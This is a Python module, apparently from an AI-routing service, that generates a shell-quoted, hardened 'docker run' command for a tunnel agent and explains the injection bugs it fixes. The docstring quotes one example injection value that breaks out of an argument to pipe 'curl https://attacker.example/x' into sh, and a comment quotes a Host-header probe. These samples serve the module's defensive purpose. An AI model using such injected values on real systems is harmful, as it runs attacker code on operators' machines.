"""Generated agent Docker command (§10.3, decision D2).

Everything in here is a string somebody **pastes into a shell**: the Servers page, the
`connect-instructions` route and the create response all hand this command out verbatim, and the bundled
configure skill tells an agent to run it as written. So every interpolated value goes through
`shlex.quote` (#951) — the command used to wrap values in double quotes with no escaping, which meant a
stored `ENGINE_URL` of `http://127.0.0.1:8000" ; curl https://attacker.example/x | sh #` broke out of its
own argument on the operator's machine, and `admin/servers.py`'s own create path handed that command to an
admin reading a foreign server's card.

The value-level guard is `proxy/ssrf.validate_tunnel_engine_url`; the quoting here is the second layer, so
that a row written before that guard existed — or a runtime setting a new version starts interpolating —
still cannot become a second command.
"""
from __future__ import annotations

import ipaddress
import re
import shlex
from urllib.parse import urlparse, urlsplit

from fastapi import Request

from .config import Settings
from .net import client_scheme

# A host[:port] is all a `ROUTER_URL` may carry (#951). `tunnel_ws_url` puts this inside the generated
# command whenever `public_url` is unset, so its authority came from the request. Starlette parses the
# `Host` header with `_HOST_RE` and falls back to `scope["server"]` on no match — measured with a raw
# socket request, `Host: x" ; touch pwn #` produced `ws://127.0.0.1:<port>/tunnel`, not the payload — so
# the shell-metacharacter path is already closed upstream on this version. What is *not* closed is an
# authority that arrives with nothing to validate it: a scope without `server` produced `ws:///tunnel`,
# an agent told to dial nothing, and a different ASGI server can put caller text in that field. Bracketed
# IPv6 and an optional port are accepted; anything else falls back to the configured port, because a
# command that dials the router this deployment actually serves beats one that dials nothing.
# A well-formed Host still selects the address by design (#10.3: a blank `public_url` means "derive it
# from the request I browsed as"), which this guard cannot refuse without breaking that rule.
_CLEAN_NETLOC = re.compile(r"^(?:[A-Za-z0-9._-]+|\[[0-9A-Fa-f:.]+\])(?::\d{1,5})?$")

# #1004: if `public_url` is blank, the generated agent command's ROUTER_URL comes from the request's
# Host header. That is still valid for a LAN deployment, but behind a reverse proxy it can be a host
# the operator did not choose — so the card and connect-instructions warn when the value was derived.
PUBLIC_URL_DERIVED_WARNING = (
    "This address came from your request; set public_url if you are behind a proxy."
)

# #1039: warnings carried beside every generated tunnel command and in connect-instructions.
TUNNEL_TOKEN_WARNING = (
    "TUNNEL_TOKEN is passed on the docker command line: it stays in shell history, process args, "
    "docker inspect and /proc/<pid>/environ. Regenerate it if this host is shared."
)
TUNNEL_WS_WARNING = (
    "This command uses ws://, so it carries your tunnel token in the clear on the network. "
    "Serve the router over https:// to get wss://."
)
BRIDGE_ENGINE_NOTE = (
    "Bridge network: a same-host engine must listen on a bridge-reachable interface (0.0.0.0 or "
    "the docker0 IP). If it only listens on loopback, replace the bridge flags with --network host "
    "(documented fallback in docs/tunnel-agent.md)."
)


def rewrite_engine_url_for_bridge(engine_url: str) -> str:
    """Rewrite a loopback ENGINE_URL to ``host.docker.internal`` for the default bridge network (#1039).

    A loopback URL (``127.0.0.1`` / ``localhost`` / ``::1``) means the engine on the inference host
    itself; inside a bridge-networked container that loopback is the container, not the host. The
    generated command therefore points at Docker's host-gateway name; a non-loopback URL is unchanged.
    """
    try:
        parsed = urlsplit(engine_url)
        host = parsed.hostname
        port = parsed.port
    except ValueError:
        return engine_url
    if parsed.scheme not in ("http", "https") or not host:
        return engine_url
    loopback = host.lower() == "localhost"
    if not loopback:
        try:
            loopback = ipaddress.ip_address(host).is_loopback
        except ValueError:
            loopback = False
    if not loopback:
        return engine_url
    netloc = "host.docker.internal" + (f":{port}" if port is not None else "")
    return parsed._replace(netloc=netloc).geturl()


def tunnel_command_warnings(router_url: str, engine_url: str) -> list[str]:
    """Operator-facing warnings for a generated tunnel command (#1039)."""
    warnings = [TUNNEL_TOKEN_WARNING]
    if router_url.startswith("ws://"):
        warnings.append(TUNNEL_WS_WARNING)
    if rewrite_engine_url_for_bridge(engine_url) != engine_url:
        warnings.append(BRIDGE_ENGINE_NOTE)
    return warnings


def tunnel_ws_url_with_source(
    settings: Settings, request: Request | None = None
) -> tuple[str, bool]:
    """Return `(wss://…/tunnel, derived_from_request)`.

    `derived_from_request` is True when `public_url` is blank and the authority was taken from the
    request's Host (or the fallback built from it), rather than from the configured setting.
    """
    base = settings.public_url
    derived = False
    if not base and request is not None:
        # #982: the scheme comes from `net.client_scheme`, not `request.url.scheme`. uvicorn used to
        # rewrite that from `X-Forwarded-Proto` for any loopback peer, which is the same middleware
        # that would hand a caller's `X-Forwarded-For` to `net.client_ip`; it is off at launch.
        scheme = client_scheme(request, trusted_proxies=settings.trusted_proxy_cidrs)
        netloc = request.url.netloc
        # #1080: blank `public_url` with a request is derived even when the Host is unusable and the
        # authority falls back to localhost: the caller still needs the warning that the address did not
        # come from a configured setting.
        derived = True
        if not netloc or not _CLEAN_NETLOC.match(netloc):
            netloc = f"localhost:{settings.port}"
        base = f"{scheme}://{netloc}"
    if not base:
        base = f"http://localhost:{settings.port}"
    parsed = urlparse(base)
    scheme = "wss" if parsed.scheme in ("https", "wss") else "ws"
    netloc = parsed.netloc
    if not _CLEAN_NETLOC.match(netloc):
        # `public_url` is validated at the write (#780), so this is the grandfathered-row path: a stored
        # value from before that guard, or one written through the config file at boot.
        netloc = f"localhost:{settings.port}"
    return f"{scheme}://{netloc}/tunnel", derived


def tunnel_ws_url(settings: Settings, request: Request | None = None) -> str:
    """Public wss://…/tunnel URL for the agent's ROUTER_URL."""
    return tunnel_ws_url_with_source(settings, request)[0]


def tunnel_router_url_insecure(settings: Settings, request: Request | None = None) -> bool:
    """True when the generated tunnel command dials ``ws://`` (token in the clear) (#1039)."""
    return tunnel_ws_url(settings, request).startswith("ws://")


def _sanitize_container_part(value: str) -> str:
    """Coerce a server friendly name into a docker-legal name segment.

    Docker container names match ``[a-zA-Z0-9][a-zA-Z0-9_.-]*``; anything else becomes a
    dash, runs collapse, and leading/trailing separators are trimmed. Returns "" if nothing
    usable remains so the caller can fall back to the id alone.
    """
    cleaned = re.sub(r"[^a-zA-Z0-9_.-]+", "-", value).strip("-_.")
    if cleaned and not cleaned[0].isalnum():  # must start with an alphanumeric
        cleaned = cleaned.lstrip("-_.")
    return cleaned


def container_name(settings: Settings, server_name: str | None, server_id: int | None) -> str:
    """Container name for the generated command: ``<base>-<sanitized name>-<id>``.

    The unique id is appended so two servers that reuse a friendly name still get distinct,
    docker-legal ``--name`` values. With no server context (e.g. a bare command preview) the
    base name is used unchanged.

    The base is coerced too (#951): it is a runtime setting, and until the write itself validated it
    (`settings_runtime.validate_tunnel_container_name`) any string could be stored and land here unquoted
    beside `--name`. Coercing at generation is what keeps an existing row's command runnable rather than
    dangerous.
    """
    base = _sanitize_container_part(settings.tunnel_container_name) or "buncha-ai-tunnel"
    if server_name is None and server_id is None:
        return base
    parts = [base]
    if server_name:
        sanitized = _sanitize_container_part(server_name)
        if sanitized:
            parts.append(sanitized)
    if server_id is not None:
        parts.append(str(server_id))
    return "-".join(parts)


def generate_docker_command(
    settings: Settings,
    tunnel_token: str,
    engine_url: str,
    request: Request | None = None,
    server_name: str | None = None,
    server_id: int | None = None,
) -> str:
    router_url = tunnel_ws_url(settings, request)
    name = container_name(settings, server_name, server_id)
    bridged_engine_url = rewrite_engine_url_for_bridge(engine_url)
    # `--name` needs no quoting: `container_name` can only produce docker-legal characters. The three
    # `-e` values and the image are the caller's or the operator's text, so each is one quoted word.
    # #1039: bridge networking by default (no --network host); hardening flags and the resource caps
    # from Settings; warning comments are valid shell and copy-paste with the command.
    warnings = [
        "# WARNING: TUNNEL_TOKEN is passed on the docker command line: it stays in shell history,",
        "# process args, docker inspect and /proc/<pid>/environ. Regenerate it if this host is shared.",
        "# Bridge network default; see docs/tunnel-agent.md if a same-host engine is loopback-only.",
    ]
    if router_url.startswith("ws://"):
        warnings.append(
            "# WARNING: ROUTER_URL uses ws://, so this command carries your tunnel token in the clear."
        )
    if bridged_engine_url != engine_url:
        warnings.append(
            "# ENGINE_URL loopback was rewritten to host.docker.internal for bridge networking."
        )
    return (
        "\n".join(warnings) + "\n"
        f"docker run -d --name {name} --restart unless-stopped \\\n"
        "  --read-only --tmpfs /tmp \\\n"
        "  --cap-drop=ALL --security-opt=no-new-privileges --pids-limit=64 \\\n"
        f"  -m {shlex.quote(settings.tunnel_memory_limit)} --cpus {shlex.quote(settings.tunnel_cpus)} \\\n"
        "  --add-host=host.docker.internal:host-gateway \\\n"
        f"  -e ROUTER_URL={shlex.quote(router_url)} \\\n"
        f"  -e TUNNEL_TOKEN={shlex.quote(tunnel_token)} \\\n"
        f"  -e ENGINE_URL={shlex.quote(bridged_engine_url)} \\\n"
        f"  {shlex.quote(settings.tunnel_image)}"
    )
